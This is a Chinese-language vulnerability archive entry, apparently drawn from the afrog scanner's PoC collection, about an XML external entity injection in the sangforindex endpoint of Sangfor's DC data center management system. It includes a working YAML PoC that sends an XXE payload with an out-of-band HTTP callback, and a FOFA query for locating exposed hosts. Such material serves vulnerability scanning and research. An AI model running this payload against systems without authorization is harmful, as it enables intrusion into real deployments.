---
title: 'sangfor-dc-sangforindex-xxe: 深信服 DC数据中心管理系统 sangforindex XML实体注入'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: 深信服DC数据中心管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-dc-sangforindex-xxe.yaml
biupoc_url: https://poc.biu.life/ti/58L81pseQ_fXsyrkbb6qyXZm8QcINX2bGsNVFE-7MRAK7uUfFqj4YXgYgovEXrUSMixNN0J4HCeQogY4GzRmQ2jsixSXoTMT7GZE_vyG3berDBZ1oR4S9tY1zsJ9p5-6VowVpNyRadkyCSQqQg
references:
- https://www.cnblogs.com/pursue-security/p/17666126.html
- https://stack.chaitin.com/vuldb/detail/c5416583-03c6-40f7-928e-9b36f567b641
- https://www.cnblogs.com/1zzZ/p/17635721.html
- https://www.ddpoc.com/DVB-2025-8807.html
- https://rivers.chaitin.cn/vuldb/c5416583-03c6-40f7-928e-9b36f567b641
- https://www.sangfor.com.cn/sec_center/details/4acda0c2552c40ab8c489d6c1e899456
- https://cn-sec.com/archives/2122794.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E6%95%B0%E6%8D%AE%E4%B8%AD%E5%BF%83%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20XML%20%E5%AE%9E%E4%BD%93%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-590-1-1.html
---

# sangfor-dc-sangforindex-xxe: 深信服 DC数据中心管理系统 sangforindex XML实体注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/58L81pseQ_fXsyrkbb6qyXZm8QcINX2bGsNVFE-7MRAK7uUfFqj4YXgYgovEXrUSMixNN0J4HCeQogY4GzRmQ2jsixSXoTMT7GZE_vyG3berDBZ1oR4S9tY1zsJ9p5-6VowVpNyRadkyCSQqQg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：深信服DC数据中心管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

深信服 DC数据中心管理系统 sangforindex 接口存在XML实体注入漏洞，攻击者可以发送特定的请求包造成XML实体注入FOFA: "SANGFOR 数据中心"

## PoC

```yaml
id: sangfor-dc-sangforindex-xxe

info:
  name: 深信服 DC数据中心管理系统 sangforindex XML实体注入
  author: zan8in
  severity: critical
  verified: true
  description: |-
    深信服 DC数据中心管理系统 sangforindex 接口存在XML实体注入漏洞，攻击者可以发送特定的请求包造成XML实体注入
    FOFA: "SANGFOR 数据中心"
  tags: sangfor,xxe
  created: 2023/09/05

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /src/sangforindex
      headers:
        Content-Type: text/xml
      body: |
        <?xml version="1.0" encoding="utf-8" ?>
        <!DOCTYPE root [
            <!ENTITY rootas SYSTEM "{{oobHTTP}}">
        ]>
        <xxx>
        &rootas;
        </xxx>
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-dc-sangforindex-xxe-深信服-dc数据中心管理系统-sangforindex-xml实体注入.yaml`](../../pocs/2025/2025_sangfor-dc-sangforindex-xxe-深信服-dc数据中心管理系统-sangforindex-xml实体注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-dc-sangforindex-xxe.yaml
- https://www.cnblogs.com/pursue-security/p/17666126.html
- https://stack.chaitin.com/vuldb/detail/c5416583-03c6-40f7-928e-9b36f567b641
- https://www.cnblogs.com/1zzZ/p/17635721.html
- https://www.ddpoc.com/DVB-2025-8807.html
- https://rivers.chaitin.cn/vuldb/c5416583-03c6-40f7-928e-9b36f567b641
- https://www.sangfor.com.cn/sec_center/details/4acda0c2552c40ab8c489d6c1e899456
- https://cn-sec.com/archives/2122794.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B7%B1%E4%BF%A1%E6%9C%8D%E6%95%B0%E6%8D%AE%E4%B8%AD%E5%BF%83%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20XML%20%E5%AE%9E%E4%BD%93%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://bbs.decoyit.com/thread-590-1-1.html
